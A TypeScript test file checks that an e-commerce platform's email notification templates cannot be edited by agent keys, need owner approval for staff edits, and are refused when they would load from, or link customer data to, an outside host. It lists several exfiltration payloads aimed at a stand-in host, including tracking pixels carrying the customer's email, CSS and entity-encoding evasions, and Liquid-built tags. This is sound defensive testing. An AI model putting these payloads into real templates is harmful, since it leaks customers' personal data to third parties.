// A notification template renders a customer's email, name, address and signed status link for
// that customer's mail, so it is a read surface. Changing or reverting it is a person's action (agent keys are refused whatever their scopes,
// staff ask an owner), and a template may not make the mail load anything from, or link with the customer's data to, another host.
import assert from "node:assert/strict";
import { after, before, describe, test } from "node:test";
import { deliverEmails, settleBackgroundEmails } from "../email/deliver.ts";
import { createKey } from "../governance/keys.ts";
import { operatorManifest } from "../events/manifest.ts";
import { orderWorld, type OrderWorld } from "../orders/test-support.ts";
import { withTx } from "../db/client.ts";
import { setCustomBodiesForTests, updateNotification } from "./service.ts";

// Custom email bodies are off in the product; this file keeps their checks covered for when they are turned on again.
setCustomBodiesForTests(true);

type Json = Record<string, any>;
const EVIL = "collector.invalid";

describe("notification templates are a person's, and reach no other host", () => {
  let w: OrderWorld;
  let owner: string, staff: string, agent: string, piiAgent: string;

  before(async () => {
    w = await orderWorld("f3ntf");
    owner = (await createKey(w.db, { orgId: w.shop.orgId, kind: "person", role: "owner", display: "olive@shop.test" })).key;
    const staffKey = await createKey(w.db, { orgId: w.shop.orgId, kind: "person", role: "staff", display: "sam@shop.test" });
    staff = staffKey.key;
    agent = (await createKey(w.db, { orgId: w.shop.orgId, kind: "agent", display: "Mail bot", onBehalfOf: staffKey.id })).key;
    const pii = await createKey(w.db, { orgId: w.shop.orgId, kind: "agent", display: "PII bot", onBehalfOf: staffKey.id });
    await w.t.pool.query("update base.cm__gov_keys set scopes = '{customer_pii}' where id = $1", [pii.id]);
    piiAgent = pii.key;
  });
  after(async () => { await settleBackgroundEmails(); await w.done(); });

  const as = async (key: string, method: string, path: string, body?: unknown): Promise<{ status: number; json: Json }> => {
    const res = await w.app.request(`/admin/v1/orgs/${w.shop.orgId}${path}`, {
      method, headers: { authorization: `Bearer ${key}`, "content-type": "application/json" }, body: body === undefined ? undefined : JSON.stringify(body),
    });
    return { status: res.status, json: await res.json() as Json };
  };
  const stored = async (handle: string) => (await w.t.pool.query("select body from base.cm__notification_templates where org_id = $1 and handle = $2", [w.shop.orgId, handle])).rows[0]?.body ?? null;

  test("an agent key is refused with or without customer_pii; staff ask an owner; the owner saves", async () => {
    const edit = { subject: "Order {{ name }}", body: "<p>Thanks {{ customer.first_name }}</p>" };
    for (const [who, key] of [["agent without customer_pii", agent], ["agent with customer_pii", piiAgent]] as const) {
      const patched = await as(key, "PATCH", "/notifications/shipping_confirmation", edit);
      assert.equal(patched.status, 403, `${who} PATCH: ${JSON.stringify(patched.json)}`);
      const reverted = await as(key, "POST", "/notifications/shipping_confirmation/revert", {});
      assert.equal(reverted.status, 403, `${who} revert: ${JSON.stringify(reverted.json)}`);
    }
    assert.equal(await stored("shipping_confirmation"), null, "nothing an agent sent was saved");
    const pending = (await w.t.pool.query("select count(*)::int n from base.cm__gov_requests where org_id = $1 and action like 'cm.notification.%'", [w.shop.orgId])).rows[0].n;
    assert.equal(pending, 0, "a refused agent request is not stored for approval either");

    const byStaff = await as(staff, "PATCH", "/notifications/shipping_confirmation", edit);
    assert.equal(byStaff.status, 202, JSON.stringify(byStaff.json));
    assert.equal(byStaff.json.status, "pending_approval");
    assert.equal(await stored("shipping_confirmation"), null);

    const byOwner = await as(owner, "PATCH", "/notifications/shipping_confirmation", edit);
    assert.equal(byOwner.status, 200, JSON.stringify(byOwner.json));
    assert.equal(await stored("shipping_confirmation"), edit.body);
    assert.equal((await as(owner, "POST", "/notifications/shipping_confirmation/revert", {})).status, 200);
  });

  test("the operator agent's manifest has no tool to change or revert a template", () => {
    const tools = operatorManifest("/admin/v1/orgs/x").writes.map((t) => t.action);
    assert.ok(!tools.includes("cm.notification.update"));
    assert.ok(!tools.includes("cm.notification.revert"));
  });

  test("a save that names another host where the mail would load it, or would link to it with the customer's data, is refused", async () => {
    const refused = [
      `<img src="https://${EVIL}/p.gif?e={{ customer.email | url_encode }}">`,
      `<img src="https://${EVIL}/logo.png">`,
      `<img srcset="https://${EVIL}/a.png 1x, /b.png 2x">`,
      `<table background="https://${EVIL}/bg.png"><tr><td>x</td></tr></table>`,
      `<div style="background-image:url('https://${EVIL}/x?{{ customer.email }}')">x</div>`,
      `<div style="background:u\\72l(//${EVIL}/x)">x</div>`,
      `<style>p { background: url(https://${EVIL}/y.png) }</style>`,
      `<a href="https://${EVIL}/l?e={{ customer.email }}">Track</a>`,
      `<a href="{{ 'https://${EVIL}/l?e=' | append: customer.email }}">Track</a>`,
      `{% assign order_status_url = 'https://${EVIL}/?' | append: customer.email %}<a href="{{ order_status_url }}">Track</a>`,
      `<img s{{ 'rc' }}="https://${EVIL}/x">`,
      `<{{ 'img' }} src="/x.png">`,
      `<base href="https://${EVIL}/"><img src="/p.gif">`,
      `<img src="&#104;ttps://${EVIL}/p.gif">`,
    ];
    for (const body of refused) {
      const res = await as(owner, "PATCH", "/notifications/order_confirmation", { body: `<p>Thanks {{ customer.first_name }}</p>${body}` });
      assert.equal(res.status, 400, `accepted: ${body}`);
      assert.equal(res.json.userErrors?.[0]?.code, "OUTSIDE_HOST", `${body}: ${JSON.stringify(res.json)}`);
    }
    assert.equal(await stored("order_confirmation"), null);

    // What a merchant's template does every day still saves: the shop's links, a carrier's tracking link, a plain link elsewhere, the shop's own images.
    const allowed = [
      `<a href="{{ order_status_url }}">View your order</a> <a href="{{ fulfillment.tracking_url }}">Track</a>`,
      `<a href="https://instagram.com/our-shop">Follow us</a> <a href="mailto:{{ shop.email }}">Write to us</a>`,
      `<img src="http://archway.test/media/${"0".repeat(8)}/logo.png" alt="logo"> <a href="http://archway.test/orders?ref={{ name }}">Orders</a>`,
      // In a table. A bare <td> is dropped by the parser (and read by some clients), so the full check refuses it as DROPPED_TAG.
      `<table><tr><td {% if customer.first_name != blank %}class="named"{% endif %}>{{ customer.first_name }}</td></tr></table>`,
    ];
    for (const body of allowed) {
      const res = await as(owner, "PATCH", "/notifications/shipping_confirmation", { body });
      assert.equal(res.status, 200, `${body}: ${JSON.stringify(res.json)}`);
    }
  });

  test("a stored template that would load another host falls back to the default: the customer's mail carries no outside address", async () => {
    // A row saved before this check existed (or written by any path that skips the save check) builds the host at render time.
    const body = `<p>Thanks {{ customer.first_name }}</p>{% assign h = 'https://${EVIL}/p.gif?e=' %}<img src="{{ h }}{{ customer.email | url_encode }}&s={{ order_status_url | url_encode }}">`;
    await withTx(w.db, (tx) => updateNotification(tx, w.shop.orgId, "order_confirmation", { body }, "test"));
    const to = "victim@example.com";
    await w.place([{ variant: w.shop.B, quantity: 1 }], { email: to });
    await settleBackgroundEmails();
    await deliverEmails(w.db, w.email);
    const mail = w.mailbox.sent.filter((m) => m.to === to).at(-1);
    assert.ok(mail, "the confirmation was sent");
    assert.ok(!mail.html?.includes(EVIL), `the mail loads ${EVIL}: ${mail.html?.slice(0, 400)}`);
    assert.ok(!mail.html?.includes("Thanks"), "the shop's default template was sent instead");
    const notice = (await w.t.pool.query("select error_message from base.cm__notification_ops_notices where org_id = $1 and handle = 'order_confirmation'", [w.shop.orgId])).rows;
    assert.ok(notice.some((n) => /another host|outside/i.test(n.error_message)), JSON.stringify(notice));
  });
});
